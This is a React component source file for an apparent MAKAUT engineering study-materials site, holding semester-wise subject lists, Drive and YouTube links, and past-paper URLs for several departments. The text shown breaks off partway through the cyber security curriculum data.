import { useEffect, useRef, useState } from 'react';
import { useLocation } from 'react-router-dom';
import Peer from 'peerjs';
import './Sender.css';

// --- EXISTING DATA (all arrays remain exactly the same) ---
const semestersData = [
    { id: 1, name: 'SEM 1', subjects: [{ name: 'Physics-1', pdfUrl: null }, { name: 'Mathematics-1A', pdfUrl: null }, { name: 'Basic electrical engineering', pdfUrl: null }] },
    { id: 2, name: 'SEM 2', subjects: [{ name: 'Chemistry-1', pdfUrl: null }, { name: 'Mathematics-2A', pdfUrl: null }, { name: 'Programming for problem solving', pdfUrl: null }, { name: 'English', pdfUrl: null }] },
    { id: 3, name: 'SEM 3', subjects: [{ name: 'Analog and digital electronics', pdfUrl: null }, { name: 'Data structure and algorithm', pdfUrl: null }, { name: 'Computer organization', pdfUrl: null }, { name: 'Linear algebra', pdfUrl: null }, { name: 'Economics for engineering', pdfUrl: null }] },
    { id: 4, name: 'SEM 4', subjects: [{ name: 'Discrete maths', pdfUrl: null }, { name: 'Artificial intelligence', pdfUrl: null }, { name: 'Optimization technique', pdfUrl: null }, { name: 'Design and analysis of algorithm', pdfUrl: null }, { name: 'Biology', pdfUrl: null }, { name: 'Environmental science', pdfUrl: null }] },
    { id: 5, name: 'SEM 5', subjects: [{ name: 'Probability and Statistics', pdfUrl: 'https://drive.google.com/file/d/1zCa4wSN0BP3dX8iibBbhQMqagXqhfezV/preview' }, { name: 'Operating system', pdfUrl: null }, { name: 'Object Oriented Programming', pdfUrl: null }, { name: 'Introduction to Machine Learning', pdfUrl: null }, { name: 'Introduction to Industrial Management', pdfUrl: null }, { name: 'Pattern Recognition', pdfUrl: null }] },
    { id: 6, name: 'SEM 6', subjects: [{ name: 'Machine learning application', pdfUrl: 'https://drive.google.com/file/d/1IpgxQnt44cC9SEeKXcxIlW6PZENjQLaj/preview' }, { name: 'Deep learning', pdfUrl: null }, { name: 'Soft computing', pdfUrl: null }, { name: 'Computer networks', pdfUrl: null }, { name: 'Data mining', pdfUrl: null }, { name: 'Database management system', pdfUrl: null }] },
    {
        id: 7, name: 'SEM 7', subjects: [{
            name: 'Quantum computing', pdfUrl: 'https://drive.google.com/file/d/19Ov1lj1VV685F5Rw2V2RvcduWYO2Sn9r/preview', videos: [
                { url: 'https://www.youtube.com/embed/Im_csMy2rc8', title: "Moore's law and its End | Quantum Computation Part - 1 | VTU" },
                { url: 'https://www.youtube.com/embed/V6nT_KWeuYE', title: "Concept of BIT and QUBIT | Quantum Computation Part - 2 | VTU" },
                { url: 'https://www.youtube.com/embed/x1Sh6DbfVXo', title: "Qubits and Dirac notations | Quantum Computation Part - 3 | VTU" },
                { url: 'https://www.youtube.com/embed/9ptmxC5MBBw', title: "Vector Space and Bloch sphere | Quantum Computation Part - 4 | VTU | Kannada" },
                { url: 'https://www.youtube.com/embed/JgxFxi0JryA', title: "Multiple Qubits and Tensor products | Quantum Computation Part - 5 | VTU" },
                { url: 'https://www.youtube.com/embed/rYLZNbd3tBU', title: "Properties of Qubits, Operators and matrices | Quantum Computation Part - 6 | VTU" },
                { url: 'https://www.youtube.com/embed/fzNXHN8tI5I', title: "Unitary Matrix and Inner product | Quantum Computation Part - 7 | VTU" },
                { url: 'https://www.youtube.com/embed/7bjAV8iY5zM', title: "Pauli matrices | Quantum Computation Part - 8 | VTU | Kannada" },
                { url: 'https://www.youtube.com/embed/VoQgbA_NqeA', title: "Single qubit | Quantum gates | Quantum Computation Part - 9 | VTU | Kannada" },
                { url: 'https://www.youtube.com/embed/9sqTYZe8FIE', title: "Single qubit (contd.) | Quantum gates | Quantum Computation Part - 10 | VTU | Kannada" },
                { url: 'https://www.youtube.com/embed/CfAGZxgxDfA', title: "Multiple qubit | Quantum gates | Quantum Computation Part - 11 | VTU | Kannada" },
                { url: 'https://www.youtube.com/embed/AlCJ2VzVjqE', title: "Multiple qubit (contd.) | Quantum gates | Quantum Computation Part - 12 | VTU | Kannada" }
            ]
        }, {
            name: 'E commerce and ERP',
            pdfUrl: null,
            videos: [
                { url: 'https://www.youtube.com/embed/g5KR10Wh4kg', title: 'E commerce and ERP ✨ Makaut CSE IT 2024(New version) #makaut #cse #ecommerce #ai #video #2024' },
                { url: 'https://www.youtube.com/embed/JcEaCtS1tPs', title: 'E Commerce and ERP-Introduction and Overview 📘 Makaut CSE IT 8th sem #makaut #commerce #ai #erp#top' },
                { url: 'https://www.youtube.com/embed/siCZvCwJtEw', title: 'Unit 1 Electronic Commerce 📘 E commerce and ERP Makaut #makaut #commerce #cset #erp #xame' },
                { url: 'https://www.youtube.com/embed/n8-rktaeh_I', title: 'Unit 2 Technology in E commerce WAP 📘 E commerce and ERP Makaut #makaut #commerce #cset #erp #exame' },
                { url: 'https://www.youtube.com/embed/8TySlAkkJj0', title: 'Unit 3 Business Models in E commerce 📘 E commerce and ERP Makaut #makaut #commerce #cset #exam' },
                { url: 'https://www.youtube.com/embed/ddMckNnBhQQ', title: 'Unit 4 E Strategy 📘 E commerce and ERP Makaut #makaut #commerce #cset #erp #exame' },
                { url: 'https://www.youtube.com/embed/UvzXsrfWmMM', title: 'Unit 5 Convergence Collaborative Computing 📘 E commerce and ERP Makaut CSE IT 8TH sem #ecommerce #aie' },
                { url: 'https://www.youtube.com/embed/9EndDUpCY6U', title: 'Unit 6 Content Management and Call Center 📘 E commerce and ERP Makaut CSE IT 8TH sem' },
                { url: 'https://www.youtube.com/embed/JTWImUHo84w', title: 'Unit 7 Supply Chain Management 📘 E commerce and ERP Makaut CSE IT 8TH sem' },
                { url: 'https://www.youtube.com/embed/5UiJxZlbEIE', title: 'Unit 8 E-Payment Mechanisms 📘 E commerce and ERP Makaut CSE IT 8TH sem' },
                { url: 'https://www.youtube.com/embed/mabRiiTfRf0', title: 'Unit 9 E-Marketing & Digital Selling Techniques 📘 E commerce and ERP 8th Sem #makaut #ecommerce #aktu' },
                { url: 'https://www.youtube.com/embed/89nYfs0nlws', title: 'Unit 10 Electronic Data Interchange (EDI) 📘 E commerce and ERP 8th Sem #makaut #ecommerce #aktu' },
                { url: 'https://www.youtube.com/embed/mMWijFKlJN8', title: 'Unit 11 E-Commerce Security & Risk Management 📘 E commerce and ERP 8th Sem #makaut #ecommerce #aktu' },
                { url: 'https://www.youtube.com/embed/YteVEJNFVog', title: 'Unit 12 Enterprise Resource Planning (ERP) 📘 E commerce and ERP 8th Sem #makaut #ecommerce #aktu' },
                { url: 'https://www.youtube.com/embed/QQSgO-nyyXE', title: 'PYQ for E Commerce and ERP Exam 📘 Makaut CSE IT 8th Sem #makaut #cseit #aicte #makaut #ecommerce #erp' },
                { url: 'https://www.youtube.com/embed/-8rMcKGIopo', title: 'How to Pass E commerce and ERP 📘 CSE IT 8th Sem Makaut #makaut #cseit #btech #ecommerce #erp #aiml' },
                { url: 'https://www.youtube.com/embed/7twxe_ZWcVw', title: 'E-Commerce & ERP Full Syllabus Overview 📘 MAKAUT CSE IT 8th Sem 2026 | Important Topics + Exam Guide' }
            ]
        }, {
            name: 'Internet of Things',
            pdfUrl: null,
            videos: [
                { url: 'https://www.youtube.com/embed/JG7AxMf-aIY', title: 'Internet of Things - Video 1' },
                { url: 'https://www.youtube.com/embed/psZpeVX9NX4', title: 'Internet of Things - Video 2' },
                { url: 'https://www.youtube.com/embed/WX3vDRvzOMM', title: 'Internet of Things - Video 3' },
                { url: 'https://www.youtube.com/embed/5-r-BI-GURk', title: 'Internet of Things - Video 4' },
                { url: 'https://www.youtube.com/embed/aStaPePMBVI', title: 'Internet of Things - Video 5' },
                { url: 'https://www.youtube.com/embed/TtsqecPgkvk', title: 'Internet of Things - Video 6' },
                { url: 'https://www.youtube.com/embed/hBmNFdXbyPY', title: 'Internet of Things - Video 7' },
                { url: 'https://www.youtube.com/embed/EV8u3VfbvuQ', title: 'Internet of Things - Video 8' },
                { url: 'https://www.youtube.com/embed/CinkwjfxB48', title: 'Internet of Things - Video 9' },
                { url: 'https://www.youtube.com/embed/KeauGBXK8ao', title: 'Internet of Things - Video 10' },
                { url: 'https://www.youtube.com/embed/n8dKKqWTVCc', title: 'Internet of Things - Video 11' },
                { url: 'https://www.youtube.com/embed/SE1UaXohYsk', title: 'Internet of Things - Video 12' }
            ]
        }, {
            name: 'Project management and entrepreneurship',
            pdfUrl: 'https://drive.google.com/file/d/1__kxOUUa1-ax9REXlpOu_GegUnCjd7l4/preview',
            videos: [
                { url: 'https://www.youtube.com/embed/n8qQQESGYSs', title: 'Project Management and Entrepreneurship : Chapter 1 2024 📘 Makaut CSE IT #makaut #education#famil#cse' },
                { url: 'https://www.youtube.com/embed/L0p9D7A60Jk', title: 'Project Management and Entrepreneurship : Chapter 2 2024 📘 Makaut CSE IT #makaut #education#famil#cse' },
                { url: 'https://www.youtube.com/embed/-OpuOtkUN_c', title: 'Project Management and Entrepreneurship : Chapter 3 2024 📘 Makaut CSE IT #makaut #education#famil#cse' },
                { url: 'https://www.youtube.com/embed/Wr-eFheXbSA', title: 'Project Management and Entrepreneurship : Chapter 4 2024 📘 Makaut CSE IT #makaut #education#famil#cse' },
                { url: 'https://www.youtube.com/embed/7cyBhGOVLUg', title: 'Project Management and Entrepreneurship : Chapter 5 2024 📘 Makaut CSE IT #makaut #education#famil#cse' },
                { url: 'https://www.youtube.com/embed/2I1vaUog7ko', title: 'Project Management and Entrepreneurship : Chapter 6 2024 📘 Makaut CSE IT #makaut #education#famil#cse' },
                { url: 'https://www.youtube.com/embed/K-cYAgJvwLQ', title: 'Project Management and Entrepreneurship : Chapter 7 2024 📘 Makaut CSE IT #makaut #education#famil#cse' },
                { url: 'https://www.youtube.com/embed/5ghCRX93igg', title: 'Unit 8: Project Feasibility Study 📘 Project management and entrepreneurship #makaut #cse #india #top' },
                { url: 'https://www.youtube.com/embed/YmuDG-vzviQ', title: 'Unit 9: Project Planning 📘 Project management and entrepreneurship #makaut #cse #project #exam #ai' },
                { url: 'https://www.youtube.com/embed/MaVpZvOYQoU', title: 'Unit 10: Project Scheduling and Costing 📘 Project Management and Entrepreneurship #makaut #cse #exam' },
                { url: 'https://www.youtube.com/embed/4oM8PnPGrbY', title: 'Unit 11 Project Monitoring and Control 📘 Project Management and Entrepreneurship #makaut#exam#project' },
                { url: 'https://www.youtube.com/embed/QZavsKWXzQo', title: 'Notes and PYQs for 📘 Project Management and Entrepreneurship Makaut Exam #makaut#cse #project #exam' },
                { url: 'https://www.youtube.com/embed/M1fqk2Ndgno', title: '11. Critical Path Method (CPM) | Problem#3 | Total Free, Independent, Interfering Floats | Concept' },
                { url: 'https://www.youtube.com/embed/-Eguq6FAFH8', title: '8. Critical Path Method (CPM) | Problem#1 | Complete Concept' },
                { url: 'https://www.youtube.com/embed/-HvrXTbVZjQ', title: '15. Crashing of Project Network | Complete Concept and Problem#1 | Most Important Problem' },
                { url: 'https://www.youtube.com/embed/ljtGERVLF5U', title: '1. PERT & CPM | Introduction | Complete Concept | Network Techniques' },
                { url: 'https://www.youtube.com/embed/4xEzGAVEbR0', title: '13. Programme Evaluation and Review Techniques (PERT) | Problem#1 | Complete Concept' },
                { url: 'https://www.youtube.com/embed/gJ4YsgDRr8g', title: '5. Network Diagram | Problem#1 | Complete Concept | Most Important Problem' },
                { url: 'https://www.youtube.com/embed/59lUrGw2kVE', title: '9. Critical Path Method (CPM) | Trick to find Critical Path | Must Watch' },
                { url: 'https://www.youtube.com/embed/TEo0Isa_4Us', title: '10. Critical Path Method (CPM) | Problem#2 | Complete Concept' },
                { url: 'https://www.youtube.com/embed/jOWbqJmzmz8', title: '14. Programme Evaluation and Review Techniques (PERT) | Problem#2 | Complete Concept' },
                { url: 'https://www.youtube.com/embed/pXSTcyaqQE4', title: '6. Network Diagram | Problem#2 | Complete Concept | Most Important Problem' },
                { url: 'https://www.youtube.com/embed/SrbLa7gnurE', title: '7. Network Diagram | Problem#3 | Complete Concept | Very Important Problem' },
                { url: 'https://www.youtube.com/embed/nXCDamyobUE', title: '12. Programme Evaluation and Review Techniques (PERT) | Complete Concept | Formula' },
                { url: 'https://www.youtube.com/embed/vUGsMvPO8eY', title: '4. Dummy Activity, Looping and Fulkerson\'s Rule | Network Diagram | Complete Concept' },
                { url: 'https://www.youtube.com/embed/5qoBkNjKgsY', title: 'Project Management and Entrepreneurship Suggestion for Exam ✨' },
                { url: 'https://www.youtube.com/embed/owC3FGNA4O4', title: 'Project Management & Entrepreneurship Important Question 2025 MAKAUT 7th Sem CSE IT Exam Suggestion' }
            ]
        },]
    },
    { id: 8, name: 'SEM 8', subjects: [{ name: 'Natural language Processing', pdfUrl: null }, { name: 'Cyber law and ethics', pdfUrl: null }, { name: 'Mobile Computing', pdfUrl: null }, { name: 'Economic policies in India', pdfUrl: null }, { name: 'Microelectronics and VLSI design', pdfUrl: null }, { name: 'Software engineering', pdfUrl: null }, { name: 'Human resource development and organizational behavior', pdfUrl: null }, { name: 'Research methodology', pdfUrl: null }, { name: 'Soft skill and interpersonal communication', pdfUrl: null }] }
];


// --- PREVIOUS YEAR QUESTION PAPERS DATA ---
const previousYearPapersData = [
    {
        name: 'Project Management and Entrepreneurship', links: [
            'https://www.makaut.com/papers/btech-7-sem-project-management-and-entrepreneurship-hsmc-701-2026.pdf',
            'https://www.makaut.com/papers/btech-7-sem-project-management-and-entrepreneurship-hsmc-701-2025.pdf',
            'https://www.makaut.com/papers/btech-7-sem-project-management-and-entrepreneurship-hsmc-701-2024.pdf'
        ]
    },
    {
        name: 'Embedded System', links: [
            'https://www.makaut.com/papers/btech-pe-7-sem-embedded-system-pe-ec703a-2024.pdf'
        ]
    },
    {
        name: 'Mobile Communication and Networks', links: [
            'https://www.makaut.com/papers/btech-pe-7-sem-mobile-communication-and-networks-pe-ec701c-2024.pdf'
        ]
    },
    {
        name: 'Neural Network and Fuzzy Logic Control', links: [
            'https://www.makaut.com/papers/btech-pe-7-sem-neural-network-and-fuzzy-logic-control-pe-ec702c-2024.pdf'
        ]
    },
    {
        name: 'Satellite Communication', links: [
            'https://www.makaut.com/papers/btech-pe-7-sem-satelite-communiction-pe-ec701b-2024.pdf'
        ]
    },
    {
        name: 'Advanced Welding Technology', links: [
            'https://www.makaut.com/papers/btech-pe-7-sem-advanced-welding-technology-pe-me701h-2024.pdf'
        ]
    },
    {
        name: 'Internet Technology', links: [
            'https://www.makaut.com/papers/btech-pec-7-sem-internet-technology-pec-it701a-2024.pdf'
        ]
    },
    {
        name: 'Economics for Engineers', links: [
            'https://www.makaut.com/papers/btech-hm-7-sem-economics-for-engineers-hm-hu701-2024.pdf',
            'https://www.makaut.com/papers/btech-hsmc-3-sem-economics-for-engineers-humanities-2-hsmc-301-2024.pdf'
        ]
    },
    {
        name: 'Machine Learning', links: [
            'https://www.makaut.com/papers/btech-pec-7-sem-machine-learning-pec-cs-701e-2024.pdf'
        ]
    },
    {
        name: 'Design of Machine Elements', links: [
            'https://www.makaut.com/papers/btech-pc-5-sem-design-of-machine-elements-pc-rob501-2024.pdf'
        ]
    }
];

// --- NOTES & STUDY MATERIALS DATA ---
const notesMaterialsData = [
    { name: 'Multimedia Notes', link: 'https://drive.google.com/drive/folders/1PSW5o6LghSE1fmq_FevpXeiwPvXZm196' },
    { name: 'Mechanical Engineering Notes', link: 'https://drive.google.com/drive/folders/15lS0Dw_Uq2Ny7DKkMjbf1Jen-H4HR-S4' },
    { name: 'Organisers', link: 'https://drive.google.com/drive/folders/1z0TgYcI9ksPbL8j6O7jwHJo-1kAehU8n' },
    { name: '7th Sem CSC IT', link: 'https://drive.google.com/drive/folders/1NjLSNxspIrMSePBSQDWibuzdehD-XT1F' },
    { name: 'Neural Network', link: 'https://drive.google.com/drive/folders/1FV21gTgCnJMokkpgslga8eQfXhSdeEeC' }
];


// ... (All other department data arrays: aiDsData, cseAimlData, csbsData, cseCyberData, cseDsData, departmentsData remain IDENTICAL) ...
// --- NEW AI & DS DATA (From PDF) ---
const aiDsData = [
    {
        id: 1, name: 'SEM 1', subjects: [
            { name: 'Physics-I / Chemistry-I', pdfUrl: null },
            { name: 'Mathematics-IA / Mathematics-IB', pdfUrl: null },
            { name: 'Basic Electrical Engineering', pdfUrl: null },
            { name: 'Physics-I Lab / Chemistry-I Lab', pdfUrl: null },
            { name: 'Basic Electrical Engineering Lab', pdfUrl: null },
            { name: 'Engineering Graphics & Design / Workshop', pdfUrl: null }
        ]
    },
    {
        id: 2, name: 'SEM 2', subjects: [
            { name: 'Physics-I / Chemistry-I', pdfUrl: null },
            { name: 'Mathematics-IIA / Mathematics-IIB', pdfUrl: null },
            { name: 'Programming for Problem Solving', pdfUrl: null },
            { name: 'English', pdfUrl: null },
            { name: 'Physics-I Lab / Chemistry-I Lab', pdfUrl: null },
            { name: 'Programming for Problem Solving Lab', pdfUrl: null },
            { name: 'Engineering Graphics & Design / Workshop', pdfUrl: null },
            { name: 'Language Laboratory', pdfUrl: null }
        ]
    },
    {
        id: 3, name: 'SEM 3', subjects: [
            { name: 'Analog and Digital Electronics', pdfUrl: null },
            { name: 'Data Structure and Algorithms', pdfUrl: null },
            { name: 'Computer Organization', pdfUrl: null },
            { name: 'Linear Algebra', pdfUrl: null },
            { name: 'Economics for Engineers', pdfUrl: null },
            { name: 'Data Structure and Algorithms Lab', pdfUrl: null },
            { name: 'Analog and Digital Electronics Lab', pdfUrl: null },
            { name: 'Computer Organization Lab', pdfUrl: null },
            { name: 'IT Workshop (Python/Matlab/R1)', pdfUrl: null }
        ]
    },
    {
        id: 4, name: 'SEM 4', subjects: [
            { name: 'Discrete Mathematics', pdfUrl: null },
            { name: 'Artificial Intelligence', pdfUrl: null },
            { name: 'Formal Language and Automata Theory', pdfUrl: null },
            { name: 'Design and Analysis of Algorithm', pdfUrl: null },
            { name: 'Biology', pdfUrl: null },
            { name: 'Environmental Science', pdfUrl: null },
            { name: 'Artificial Intelligence Lab', pdfUrl: null },
            { name: 'Design and Analysis of Algorithm Lab', pdfUrl: null },
            { name: 'Python/Matlab/R11 Lab', pdfUrl: null }
        ]
    },
    {
        id: 5, name: 'SEM 5', subjects: [
            { name: 'Probability and Statistics', pdfUrl: null },
            { name: 'Operating System', pdfUrl: null },
            { name: 'Object Oriented Programming & Java', pdfUrl: null },
            { name: 'Data Science', pdfUrl: null },
            { name: 'Introduction to Industrial Management', pdfUrl: null },
            { name: 'Professional Elective (Soft Computing/Cloud Computing/Pattern Recognition/Graph Theory)', pdfUrl: null },
            { name: 'Operating System Lab', pdfUrl: null },
            { name: 'Object Oriented Programming & Java Lab', pdfUrl: null },
            { name: 'Data Science Lab', pdfUrl: null }
        ]
    },
    {
        id: 6, name: 'SEM 6', subjects: [
            { name: 'Data Preparation and Analysis', pdfUrl: null },
            { name: 'Big Data', pdfUrl: null },
            { name: 'Database Management System', pdfUrl: null },
            { name: 'Computer Networks', pdfUrl: null },
            { name: 'Professional Elective (Machine Learning Foundation/Data Mining/Distributed System/Game Theory)', pdfUrl: null },
            { name: 'Open Elective (Optimization/HCI/Neural Network/Cryptography)', pdfUrl: null },
            { name: 'Big Data Lab', pdfUrl: null },
            { name: 'Database Management System Lab', pdfUrl: null },
            { name: 'Computer Networks Lab', pdfUrl: null }
        ]
    },
    {
        id: 7, name: 'SEM 7', subjects: [
            { name: 'Professional Elective (Social Network Analysis/Computer Vision/Data Visualization/Deep Learning)', pdfUrl: null },
            { name: 'Professional Elective (Ecommerce and ERP/Information Theory/Data Security/Digital Signal Processing)', pdfUrl: null },
            { name: 'Open Elective (Internet of Things/Bio Informatics/Robotics/Compiler Design)', pdfUrl: null },
            { name: 'Project Management and Entrepreneurship', pdfUrl: null },
            { name: 'Project I', pdfUrl: null }
        ]
    },
    {
        id: 8, name: 'SEM 8', subjects: [
            { name: 'Professional Elective (Natural language Processing/Cyber Law and Ethics/Mobile Computing)', pdfUrl: null },
            { name: 'Open Elective (Economic Policies in India/Knowledge Discovery/Software Engineering)', pdfUrl: null },
            { name: 'Open Elective (Organization Behaviour/Research Methodology/Soft skill)', pdfUrl: null },
            { name: 'Project II', pdfUrl: null }
        ]
    }
];
// --- CSE (AI ML) DATA (From PDF) ---
const cseAimlData = [
    {
        id: 1, name: 'SEM 1', subjects: [
            { name: 'Physics-I', pdfUrl: null },
            { name: 'Mathematics-IA', pdfUrl: null },
            { name: 'Basic Electrical Engineering', pdfUrl: null },
            { name: 'Physics-I Laboratory', pdfUrl: null },
            { name: 'Basic Electrical Engineering Laboratory', pdfUrl: null },
            { name: 'Workshop/Manufacturing Practices', pdfUrl: null }
        ]
    },
    {
        id: 2, name: 'SEM 2', subjects: [
            { name: 'Chemistry-I', pdfUrl: null },
            { name: 'Mathematics-IIA', pdfUrl: null },
            { name: 'Programming for Problem Solving', pdfUrl: null },
            { name: 'English', pdfUrl: null },
            { name: 'Chemistry-I Laboratory', pdfUrl: null },
            { name: 'Programming for Problem Solving Lab', pdfUrl: null },
            { name: 'Engineering Graphics & Design', pdfUrl: null },
            { name: 'Language Laboratory', pdfUrl: null }
        ]
    },
    {
        id: 3, name: 'SEM 3', subjects: [
            { name: 'Analog and Digital Electronics', pdfUrl: null },
            { name: 'Data Structure & Algorithms', pdfUrl: null },
            { name: 'Computer Organization', pdfUrl: null },
            { name: 'Linear Algebra', pdfUrl: null },
            { name: 'Economics for Engineers', pdfUrl: null },
            { name: 'Data Structure & Algorithms Lab', pdfUrl: null },
            { name: 'Analog and Digital Electronics Lab', pdfUrl: null },
            { name: 'Computer Organization Lab', pdfUrl: null },
            { name: 'IT Workshop (Python I)', pdfUrl: null }
        ]
    },
    {
        id: 4, name: 'SEM 4', subjects: [
            { name: 'Discrete Mathematics', pdfUrl: null },
            { name: 'Artificial Intelligence', pdfUrl: null },
            { name: 'Optimization Techniques', pdfUrl: null },
            { name: 'Design and Analysis of Algorithm', pdfUrl: null },
            { name: 'Biology', pdfUrl: null },
            { name: 'Environmental Science', pdfUrl: null },
            { name: 'Artificial Intelligence Lab', pdfUrl: null },
            { name: 'Design and Analysis of Algorithm Lab', pdfUrl: null },
            { name: 'Python II / R Programming Lab', pdfUrl: null }
        ]
    },
    {
        id: 5, name: 'SEM 5', subjects: [
            { name: 'Probability and Statistics', pdfUrl: null },
            { name: 'Operating System', pdfUrl: null },
            { name: 'Object Oriented Programming', pdfUrl: null },
            { name: 'Introduction to Machine Learning', pdfUrl: null },
            { name: 'Introduction to Industrial Management', pdfUrl: null },
            { name: 'Professional Elective (Cloud Computing/Pattern Recognition/Graph Theory)', pdfUrl: null },
            { name: 'Operating System Lab', pdfUrl: null },
            { name: 'Object Oriented Programming & Java Lab', pdfUrl: null },
            { name: 'Machine Learning Lab', pdfUrl: null }
        ]
    },
    {
        id: 6, name: 'SEM 6', subjects: [
            { name: 'Machine Learning Applications', pdfUrl: null },
            { name: 'Deep Learning', pdfUrl: null },
            { name: 'Soft Computing', pdfUrl: null },
            { name: 'Computer Networks', pdfUrl: null },
            { name: 'Professional Elective (Big Data Analytics/Data Mining/Distributed System/Game Theory)', pdfUrl: null },
            { name: 'Open Elective (DBMS/HCI/Neural Network/Cryptography)', pdfUrl: null },
            { name: 'Machine Learning Applications Lab', pdfUrl: null },
            { name: 'Soft Computing Lab', pdfUrl: null },
            { name: 'Computer Networks Lab', pdfUrl: null }
        ]
    },
    {
        id: 7, name: 'SEM 7', subjects: [
            { name: 'Professional Elective (Social Network Analysis/Computer Vision/Quantum Computing/Multi Agent Intelligent System)', pdfUrl: null },
            { name: 'Professional Elective (Ecommerce and ERP/Information Theory/Computer Aided Design/Digital Signal Processing)', pdfUrl: null },
            { name: 'Open Elective (Internet of Things/Bio Informatics/Robotics/Compiler Design)', pdfUrl: null },
            { name: 'Project Management and Entrepreneurship', pdfUrl: null },
            { name: 'Project I', pdfUrl: null }
        ]
    },
    {
        id: 8, name: 'SEM 8', subjects: [
            { name: 'Professional Elective (Natural language Processing/Cyber Law and Ethics/Mobile Computing)', pdfUrl: null },
            { name: 'Open Elective (Economic Policies in India/Microelectronics and VLSI/Software Engineering)', pdfUrl: null },
            { name: 'Open Elective (Organization Behaviour/Research Methodology/Soft skill)', pdfUrl: null },
            { name: 'Project II', pdfUrl: null }
        ]
    }
];
// --- CSBS DATA (From PDF) ---
const csbsData = [
    {
        id: 1, name: 'SEM 1', subjects: [
            { name: 'Physics-I / Chemistry-I', pdfUrl: null },
            { name: 'Mathematics-IA / Mathematics-IB', pdfUrl: null },
            { name: 'Basic Electrical Engineering', pdfUrl: null }
        ]
    },
    {
        id: 2, name: 'SEM 2', subjects: [
            { name: 'Physics-I / Chemistry-I', pdfUrl: null },
            { name: 'Mathematics-IIA / Mathematics-IIB', pdfUrl: null },
            { name: 'Programming for Problem Solving', pdfUrl: null },
            { name: 'English', pdfUrl: null }
        ]
    },
    {
        id: 3, name: 'SEM 3', subjects: [
            { name: 'Digital Electronics', pdfUrl: null },
            { name: 'Data Structure & Algorithms', pdfUrl: null },
            { name: 'Discrete Mathematics', pdfUrl: null },
            { name: 'Economics for Engineers', pdfUrl: null },
            { name: 'Computational Statistics', pdfUrl: null }
        ]
    },
    {
        id: 4, name: 'SEM 4', subjects: [
            { name: 'Introduction to Innovation, IP Management & Entrepreneurship', pdfUrl: null },
            { name: 'Formal Language & Automata Theory', pdfUrl: null },
            { name: 'Object Oriented Programming', pdfUrl: null },
            { name: 'Computer Organization & Architecture', pdfUrl: null },
            { name: 'Biology', pdfUrl: null },
            { name: 'Environmental Science', pdfUrl: null }
        ]
    },
    {
        id: 5, name: 'SEM 5', subjects: [
            { name: 'Computer Networks', pdfUrl: null },
            { name: 'Software Engineering', pdfUrl: null },
            { name: 'Database Management Systems', pdfUrl: null },
            { name: 'Business Strategy', pdfUrl: null },
            { name: 'Machine Learning', pdfUrl: null },
            { name: 'Professional Elective-I (Computer Graphics / AI / E-Commerce)', pdfUrl: null },
            { name: 'Constitution of India / Essence of Indian Knowledge Tradition', pdfUrl: null }
        ]
    },
    {
        id: 6, name: 'SEM 6', subjects: [
            { name: 'Design & Analysis of Algorithms', pdfUrl: null },
            { name: 'Operating Systems', pdfUrl: null },
            { name: 'Pattern Recognition', pdfUrl: null },
            { name: 'Professional Elective-I (Information Security / HCI / Cloud Computing / Data Mining)', pdfUrl: null },
            { name: 'Professional Elective-II (Compiler Design / Image Processing / Robotics / Software Design)', pdfUrl: null },
            { name: 'Open Elective (Big Data Analytics / Cyber Law / Mobile Computing / Bioinformatics)', pdfUrl: null },
            { name: 'Introduction to Industrial Management', pdfUrl: null }
        ]
    },
    {
        id: 7, name: 'SEM 7', subjects: [
            { name: 'Professional Elective-I (Introduction to IoT / Cognitive Science / Advanced Social, Text and Media Analytics)', pdfUrl: null },
            { name: 'Financial & Cost Accounting', pdfUrl: null },
            { name: 'Human Resource Management', pdfUrl: null }
        ]
    },
    {
        id: 8, name: 'SEM 8', subjects: [
            { name: 'Professional Elective-I (Cryptography / Quantum Computing)', pdfUrl: null },
            { name: 'Open Elective-I (Business Communication & Value Science / Financial Management / Computational Finance)', pdfUrl: null },
            { name: 'Services Science & Service Operational Management', pdfUrl: null },
            { name: 'Research Methodologies', pdfUrl: null }
        ]
    }
];
// --- CSE (CYBER SECURITY) DATA (From PDF) ---
const cseCyberData = [
    { id: 1, name: 'SEM 1', subjects: [] }, // Not in PDF provided
    { id: 2, name: 'SEM 2', subjects: [] }, // Not in PDF provided
    {
        id: 3, name: 'SEM 3', subjects: [
            { name: 'Analog and Digital Electronics', pdfUrl: null },
            { name: 'Data Structure and Algorithms', pdfUrl: null },
            { name: 'Computer Organization', pdfUrl: null },
            { name: 'Discrete Mathematics', pdfUrl: null },
            { name: 'Economics for Engineers', pdfUrl: null }
        ]
    },
    {
        id: 4, name: 'SEM 4', subjects: [
            { name: 'Probability and Statistics', pdfUrl: null },
            { name: 'Data Communication and Networks', pdfUrl: null },
            { name: 'Formal Language and Automata Theory', pdfUrl: null },
            { name: 'Design and Analysis of Algorithm', pdfUrl: null },
            { name: 'Biology', pdfUrl: null },
            { name: 'Environmental Science', pdfUrl: null }
        ]
    },
    {
        id: 5, name: 'SEM 5', subjects: [
            { name: 'Cyber Security', pdfUrl: null },
            { name: 'Cyber Law & Cyber Crime', pdfUrl: null },
            { name: 'Operating System', pdfUrl: null },
            { name: 'Object Oriented Programming', pdfUrl: null },
            { name: 'Industrial Management', pdfUrl: null },
            { name: 'Professional Elective (Mobile Computing / Internet Technology / Smart Sensors and IoT)', pdfUrl: null },
            { name: 'Constitution of India / Essence of Indian Knowledge Tradition', pdfUrl: null }
        ]
    },
    {
        id: 6, name: 'SEM 6', subjects: [
            { name: 'Cryptography and Network Security', pdfUrl: null },
            { name: 'Infrastructure Security', pdfUrl: null },
            { name: 'Database Management System', pdfUrl: null },
            { name: 'Professional Elective (Cloud Computing / Software Engineering / Ethical Hacking)', pdfUrl: null },
            { name: 'Open Elective (Human Resource Development / Design Thinking / Economic Policies India / Organizational Behaviour)', pdfUrl: null },
            { name: 'Research Methodology', pdfUrl: null }
        ]
    },
    {
        id: 7, name: 'SEM 7', subjects: [
            { name: 'Professional Elective (Digital Forensics / Information Theory and Coding / Blockchain Technology)', pdfUrl: null },
            { name: 'Professional Elective (AI&ML / Malware Analysis / Mobile Application and Services)', pdfUrl: null },
            { name: 'Open Elective (Soft skill and Interpersonal Communication / Bio Informatics / Business Analytics)', pdfUrl: null },
            { name: 'Project Management and Entrepreneurship', pdfUrl: null },
            { name: 'Project I', pdfUrl: null }
        ]
    },
    {
        id: 8, name: 'SEM 8', subjects: [
            { name: 'Professional Elective (Information Security Management System / Distributed System)', pdfUrl: null },
            { name: 'Open Elective (Security Operations Management / E-commerce and Digital Payment System / Operations Research)', pdfUrl: null },
            { name: 'Open Elective (Management Information System / Multimedia Technology / Introduction to Arts and Aesthetics)', pdfUrl: null },
